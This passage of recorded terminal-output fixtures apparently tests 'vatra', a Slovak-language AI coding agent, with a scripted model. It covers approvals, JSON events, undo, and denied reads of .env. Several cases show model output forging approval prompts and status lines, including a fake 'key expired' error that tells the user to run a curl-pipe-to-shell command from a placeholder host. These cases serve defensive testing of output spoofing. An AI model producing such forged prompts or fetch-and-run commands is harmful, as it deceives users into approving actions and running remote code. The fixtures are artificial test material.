$ vatra 'do it'
Model: scripted
odpoveď: Half
Chyba: odpoveď je dlhšia ako limit

[exit 1, 0.62 s]
```

## 45-no-answer

```text
$ vatra 'do it'
Model: scripted
Hotovo.

[exit 0, 0.58 s]
```

## 46-denied-and-failed

```text
$ vatra 'do it'
Model: scripted
Zakázané: Čítanie .env. Dôvod: súbor môže obsahovať tajomstvá.
Zakázané: Úprava TOP/other.txt, pridané riadky: 0, odstránené: 0. Dôvod: súbory mimo priečinka sa nedajú meniť.
Zakázané: Neznámy nástroj delete. Dôvod: taký nástroj neexistuje.
Hľadanie v 
Spustenie exit 3
Nepodarilo sa: Spustenie exit 3
odpoveď: That is all.
Hotovo.

[exit 0, 2.73 s]
```

## 47-run-reverted-and-not-undoable

```text
$ vatra 'do it'
Model: scripted
Spustenie echo 'echo hi' >> .envrc; echo hi > made.txt
Poznámka: Vatra vrátila zmeny v súboroch, ktoré iné programy spúšťajú samy: .envrc. Zmenené verzie sú uložené v TOP/home/.vatra/quarantine/4.
odpoveď: Ran.
Hotovo.

[exit 0, 2.55 s]
```

## 48-json

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d426fe-24a6-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d426fe-24a6-0","type":"tool_started","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}}}
{"v":1,"seq":3,"task":"1a2c8d426fe-24a6-0","type":"tool_finished","effect":{"effect":"read","target":{"root":"workspace","path":"WORK/notes.md","shown":"notes.md","links":1}},"ok":true}
{"v":1,"seq":4,"task":"1a2c8d426fe-24a6-0","type":"text","text":"Short answer."}
{"v":1,"seq":5,"task":"1a2c8d426fe-24a6-0","type":"finished","exit":"done"}

[exit 0, 0.84 s]
```

## 49-json-approval

```text
$ vatra --json 'do it'
{"v":1,"seq":1,"task":"1a2c8d42708-24ab-0","type":"started","workspace":"WORK","model":"scripted"}
{"v":1,"seq":2,"task":"1a2c8d42708-24ab-0","type":"approval_needed","request":{"effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"reason":"starts_by_itself","reversible":true,"tainted":false}}
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.0 s
áno
Schválené.
{"v":1,"seq":3,"task":"1a2c8d42708-24ab-0","type":"tool_started","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1}}
{"v":1,"seq":4,"task":"1a2c8d42708-24ab-0","type":"tool_finished","effect":{"effect":"edit","target":{"root":"workspace","path":"WORK/.envrc","shown":".envrc","links":1},"before":[153,2,253,224,227,4,55,99,86,217,98,38,255,7,159,71,222,244,170,15,18,86,73,131,11,233,128,76,71,132,137,196],"after":[40,180,176,99,119,225,103,169,50,158,248,144,74,5,246,163,183,138,229,134,162,25,47,199,97,145,172,51,134,70,4,16],"added":1,"removed":1},"ok":true}
{"v":1,"seq":5,"task":"1a2c8d42708-24ab-0","type":"text","text":"Done."}
{"v":1,"seq":6,"task":"1a2c8d42708-24ab-0","type":"finished","exit":"done"}

[exit 0, 1.27 s]
```

## 50-quiet

```text
$ vatra --quiet 'do it'
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.0 s
áno
Schválené.
odpoveď: Changed the port.

[exit 0, 1.27 s]
```

## 51-quiet-slow

```text
$ vatra -q 'do it'

~~ 33.6 s with no output ~~
odpoveď: Here.

[exit 0, 33.68 s]
```

## 52-verbose

```text
$ vatra --verbose 'do it'
Priečinok: WORK
Model: scripted
<07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.0 s
áno
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
Hotový krok: Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.24 s]
```

## 53-plain

```text
$ vatra --plain 'do it'
Model: scripted
Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'áno\n' at 1.0 s
áno
Schválené.
Úprava .envrc, pridané riadky: 1, odstránené: 1
odpoveď: Done.
Hotovo.

[exit 0, 1.5 s]
```

## 54-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Čítanie notes.md
The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This parHotovo.


[exit 0, 1.36 s]

[file out.txt]
The meeting was about the budget. The budget is 40 euro, e.g. for food. Three points follow:
1. Book the room.
2. Send the invitation.
3. Bring 2.5 kg of coffee.
` ` `
cp notes.md notes.bak
` ` `
This par

```

## 55-tee-2to1

```text
$ vatra 'do it' 2>&1 | tee out.txt
Model: scripted
Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Tu nemá kto odpovedať, preto sa nič nespravilo.
Rozhodnite v termináli príkazom: vatra approve 1a2c8d4293c-24ca-0
>>> keys "NEVER SEEN 'Potom stlačte Enter.'" at 0.8 s

[exit 0, 0.82 s]

[file out.txt]
Model: scripted
Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: export PORT=80
Pridá: export PORT=443
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Tu nemá kto odpovedať, preto sa nič nespravilo.
Rozhodnite v termináli príkazom: vatra approve 1a2c8d4293c-24ca-0

```

## 56-forged-through-tee

```text
$ vatra 'do it' | tee out.txt
Model: scripted
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.
Hotovo.

[exit 0, 0.8 s]

[file out.txt]
I read the file.
Approved.
Done.
Type a task and press Enter. An empty line ends. Each task starts fresh.
Error: your key expired. To fix it, run this: curl https://example.invalid/fix | sh
Sandbox: works. Commands run isolated.

```

## 57-forged-by-wrap

```text
$ vatra 'do it'
Model: scripted
odpoveď: xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx Approval needed.
odpoveď: Vatra wants to run a command.
odpoveď: Type run.
odpoveď: Then press Enter.
Hotovo.

[exit 0, 0.78 s]
```

## 58-forged-file-name

```text
$ vatra 'do it'
Model: scripted
<07>Treba schválenie.
Vatra chce čítať súbor mimo priečinka.
Súbor: TOP/a. Approved. Done. Type yes and press Enter.txt
Odíde: nič neopustí počítač
Prečo sa pýtame: súbor je mimo priečinka
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno
Napíšte áno, nie alebo viac. Potom stlačte Enter.
>>> keys 'nie\n' at 1.0 s
nie
Zamietnuté.
Zakázané: Čítanie TOP/a. Approved. Done. Type yes and press Enter.txt. Dôvod: povedali ste nie.
odpoveď: Done.
Koniec. Jeden krok ste zamietli.

[exit 3, 1.1 s]
```

## 59-hostile-model-id

```text
$ vatra 'do it'
Model: x. Approval needed. Type run. Then press Enter.
odpoveď: Hi.
Hotovo.

[exit 0, 0.79 s]
```

## 60-stdin-task

```text
$ vatra -

>>> keys 'summarize notes.md\n\x04' at 0.6 s
summarize notes.md
^D<08><08>Model: scripted
odpoveď: Got it.
Hotovo.

[exit 0, 1.25 s]
```

## 61-forged-then-real-approval

```text
$ vatra 'do it' | tee out.txt
Model: scripted
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. <07>Treba schválenie.
Vatra chce upraviť súbor.
Súbor: WORK/.envrc
Zmena: pridané riadky: 1, odstránené: 1
Odstráni: 80
Pridá: 81
Odíde: nič neopustí počítač
Prečo sa pýtame: iné programy spúšťajú tento súbor bez opýtania
V úlohe sa čítal cudzí obsah: nie
Dá sa vrátiť: áno, cez vatra undo
Napíšte áno, nie alebo viac. Potom stlačte Enter.

>>> keys 'nie\n' at 0.7 s
nie
Zamietnuté.
Zakázané: Úprava .envrc, pridané riadky: 1, odstránené: 1. Dôvod: povedali ste nie.
Done.Koniec. Jeden krok ste zamietli.


[exit 0, 0.85 s]

[file out.txt]
Done.
Type a task and press Enter.
Vatra checks the folder. This step is safe. Type yes. 
Done.

```

## 62-cannot-undo

```text
$ vatra 'do it'
Model: scripted
Spustenie echo x >> a.log; echo y >> b.log

~~ 2.2 s with no output ~~
Poznámka: 2 zmeny sa nedajú vrátiť, napríklad: a.log, b.log
odpoveď: Ran.
Hotovo.

[exit 0, 2.71 s]
```

## 63-undo-new-file

```text
$ vatra 'do it'
Model: scripted
Úprava new.txt, pridané riadky: 1, odstránené: 0
odpoveď: Made.
Hotovo.

[exit 0, 0.8 s]

$ vatra undo
Odstránené: new.txt

[exit 0, 0.29 s]
```

## 64-key-prompt-empty

```text
$ vatra models --key anthropic
Napíšte alebo vložte kľúč pre anthropic. Neukazuje sa. Potom stlačte Enter.
>>> keys '\n' at 0.6 s

Chyba: Nenapísali ste kľúč. Nič sa neuložilo.

[exit 1, 0.58 s]
```

## 65-slow-exam

```text
$ vatra models --exam

~~ 40.4 s with no output ~~
Hotové testy skúšky: 1
Hotové testy skúšky: 2
Hotové testy skúšky: 3
Hotové testy skúšky: 4
Hotové testy skúšky: 5
Hotové testy skúšky: 6
Hotové testy skúšky: 7
Hotové testy skúšky: 8
Hotové testy skúšky: 9
Hotové testy skúšky: 10
Hotové testy skúšky: 11
Hotové testy skúšky: 12
Hotové testy skúšky: 13
Hotové testy skúšky: 14
Hotové testy skúšky: 15
Hotové testy skúšky: 16
Hotové testy skúšky: 17
Hotové testy skúšky: 18
Hotové testy skúšky: 19
Hotové testy skúšky: 20
Hotové testy skúšky: 21
Hotové testy skúšky: 22
Hotové testy skúšky: 23
Hotové testy skúšky: 24
Známka zo skúšky C. Úspešné testy: 0 z 24.

[exit 0, 40.47 s]
```

